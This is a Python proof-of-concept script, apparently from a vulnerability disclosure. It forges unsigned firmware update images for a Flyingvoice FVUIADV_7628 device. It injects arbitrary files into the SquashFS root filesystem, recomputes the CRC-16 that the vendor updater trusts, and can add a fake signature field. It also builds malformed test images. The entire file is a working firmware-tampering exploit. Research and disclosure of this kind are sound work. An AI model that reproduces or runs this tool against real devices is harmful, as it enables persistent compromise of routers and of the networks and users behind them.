#!/usr/bin/env python3
"""B15-24 PoC: forge an unsigned Flyingvoice "FVUIADV_7628" update image.

The vendor updater (sbin/upgrade_file_check.sh + lib/libmtd_op.so:mtd_update_image)
only checks values that are stored in clear text inside the first 64 KiB of the image:

    magic=67885285
    APP=<offset> <size> <crc16> <version>
    SUPPORT_HW_LIST=... / SUPPORT_SW_LIST=... / SUPPORT_LD_LIST=...

No key, secret or vendor tool is needed. The CRC is plain CRC-16/XMODEM
(poly 0x1021, init 0, MSB first, no final xor) over the APP region - this is the
loop at libmtd_op.so 0xb058-0xb1a0 (crc register starts at 0: `move $20,$zero`
at 0xb050) compared with header field 3 at 0xb1f4.

Usage (all paths are lab scratch; nothing here talks to a device):
    forge_image.py info   <vendor.bin>
    forge_image.py forge  <vendor.bin> <rootfs_dir> <extra_dir> <out.bin> [--mksquashfs PATH] [--signature PRODUCT_ID]
    forge_image.py nocrc  <vendor.bin> <forged.bin> <out.bin>   # forged body, OLD header
    forge_image.py badmagic <vendor.bin> <out.bin>
"""
import binascii
import os
import shutil
import subprocess
import sys

MAGIC = "67885285"


def crc16(data: bytes) -> int:
    """CRC-16/XMODEM == the vendor loop at libmtd_op.so 0xb058 (poly 0x1021, init 0)."""
    return binascii.crc_hqx(data, 0)


def parse_header(img: bytes) -> dict:
    """Split the 64 KiB text header into its NUL separated key=value fields."""
    fields = [f.decode("latin1") for f in img[:0x10000].split(b"\x00") if f]
    hdr = {"fields": fields}
    for f in fields:
        if f.startswith("magic="):
            hdr["magic"] = f[6:]
        elif f.startswith("APP="):
            off, size, crc, ver = f[4:].split()
            hdr.update(app_off=int(off, 16), app_size=int(size, 16),
                       app_crc=int(crc, 16), app_ver=ver, app_line=f)
    return hdr


def info(path: str) -> None:
    img = open(path, "rb").read()
    h = parse_header(img)
    calc = crc16(img[h["app_off"]:h["app_off"] + h["app_size"]])
    print("file            :", path)
    print("file size       :", len(img))
    for f in h["fields"]:
        first = f.split("\n")[0]
        print("header field    :", first[:70] + (" ..." if f != first else ""))
    print("APP offset/size : 0x%x / 0x%x (end 0x%x)" % (h["app_off"], h["app_size"], h["app_off"] + h["app_size"]))
    print("APP crc16 header: 0x%04x" % h["app_crc"])
    print("APP crc16 calc  : 0x%04x  -> %s" % (calc, "MATCH" if calc == h["app_crc"] else "MISMATCH"))
    print("signature field : %s" % ("PRESENT" if any(k in img[:0x10000].lower() for k in (b"sign", b"rsa", b"ecdsa", b"cert")) else "NONE"))


def build_header(fields, app_line: str, sig_token: str = "") -> bytes:
    """Re-assemble the text header (new APP line, optional FIRMWARE_SIGNATURE=<product_id>, everything else verbatim)."""
    out = []
    for f in fields:
        if f.startswith("FIRMWARE_SIGNATURE=") and sig_token:
            continue
        out.append(app_line if f.startswith("APP=") else f)
    if sig_token:
        out.append("FIRMWARE_SIGNATURE=" + sig_token)
    blob = b"\x00".join(x.encode("latin1") for x in out) + b"\x00"
    if len(blob) > 0x10000:
        raise SystemExit("header too large")
    return blob + b"\x00" * (0x10000 - len(blob))


def forge(vendor: str, rootfs: str, extra: str, out: str, mksquashfs: str, sig_token: str = "") -> None:
    img = open(vendor, "rb").read()
    h = parse_header(img)
    app_off, app_size = h["app_off"], h["app_size"]
    # The SquashFS rootfs starts where the kernel uImage ends: find the last
    # "hsqs" magic inside the APP region.
    sq_off = img.rfind(b"hsqs", app_off, app_off + app_size)
    print("kernel region   : 0x%x-0x%x (%d bytes, copied unchanged)" % (app_off, sq_off, sq_off - app_off))
    print("squashfs        : 0x%x-0x%x (%d bytes)" % (sq_off, app_off + app_size, app_off + app_size - sq_off))
    devtab = out + ".devtable"
    # mksquashfs evaluates pseudo definitions only on a single source tree, so the
    # attacker's files are copied into the (scratch) extraction first and removed again.
    added = []
    for parent, _dirs, files in os.walk(extra):
        for name in files:
            src = os.path.join(parent, name)
            rel = os.path.relpath(src, extra)
            dst = os.path.join(rootfs, rel)
            os.makedirs(os.path.dirname(dst), exist_ok=True)
            shutil.copy2(src, dst)
            added.append(dst)
    # unsquashfs cannot create /dev/console as a normal user; put it back with a
    # mksquashfs pseudo-file definition (format: "name c mode uid gid major minor").
    devtab = out + ".devtable"
    open(devtab, "w").write("dev/console c 0600 0 0 5 1\n")
    sq_new = out + ".squashfs"
    cmd = [mksquashfs, rootfs, sq_new, "-noappend", "-all-root", "-comp", "xz", "-b", "262144",
           "-no-progress", "-processors", "4", "-pf", devtab]
    print("build squashfs  : mksquashfs <rootfs+extra> <out.squashfs> " + " ".join(cmd[3:-6]))
    try:
        subprocess.run(cmd, check=True, stdout=subprocess.DEVNULL)
    finally:
        for dst in added:
            os.remove(dst)
    sq = open(sq_new, "rb").read()
    if len(sq) > app_off + app_size - sq_off:
        new_app_size = (sq_off - app_off) + len(sq)
        body = img[app_off:sq_off] + sq
        print("rootfs grew     : APP size 0x%x -> 0x%x" % (app_size, new_app_size))
    else:
        pad = app_off + app_size - sq_off - len(sq)
        body = img[app_off:sq_off] + sq + b"\xff" * pad
        new_app_size = app_size
        print("rootfs padded   : %d bytes of 0xff appended (APP size unchanged)" % pad)
    crc = crc16(body)
    ver = h["app_ver"]
    app_line = "APP=0x%x 0x%x 0x%x %s" % (app_off, new_app_size, crc, ver)
    open(out, "wb").write(build_header(h["fields"], app_line, sig_token) + body)
    print("new APP line    :", app_line)
    print("forged image    :", out, "(%d bytes)" % (0x10000 + len(body)))
    for p in (sq_new, devtab):
        try:
            os.remove(p)
        except OSError:
            pass
    info(out)


def nocrc(forged: str, vendor: str, out: str) -> None:
    """Forged APP region but the ORIGINAL header: the CRC field is the only content gate.

    The vendor header is kept byte for byte (size 0x13f7cb1, crc16 0x957b) and the
    body is the forged one, truncated to the vendor-declared APP size.
    """
    v = open(vendor, "rb").read()
    f = open(forged, "rb").read()
    h = parse_header(v)
    open(out, "wb").write(v[:0x10000] + f[0x10000:0x10000 + h["app_size"]])
    print("wrote", out, "(forged APP region, stale vendor header crc16 0x%04x)" % h["app_crc"])
    info(out)


def badmagic(vendor: str, out: str) -> None:
    img = bytearray(open(vendor, "rb").read())
    assert img[:6] == b"magic="
    img[6:14] = b"00000000"
    open(out, "wb").write(img)
    print("wrote", out, "(magic=00000000, APP region untouched)")
    info(out)


def main() -> None:
    a = sys.argv[1:]
    if len(a) >= 2 and a[0] == "info":
        info(a[1])
    elif len(a) >= 5 and a[0] == "forge":
        mksq = shutil.which("mksquashfs") or "mksquashfs"
        if "--mksquashfs" in a:
            mksq = a[a.index("--mksquashfs") + 1]
        sig_tok = a[a.index("--signature") + 1] if "--signature" in a else ""
        forge(a[1], a[2], a[3], a[4], mksq, sig_tok)
    elif len(a) == 4 and a[0] == "nocrc":
        nocrc(a[2], a[1], a[3])
    elif len(a) == 3 and a[0] == "badmagic":
        badmagic(a[1], a[2])
    else:
        raise SystemExit(__doc__)


if __name__ == "__main__":
    main()
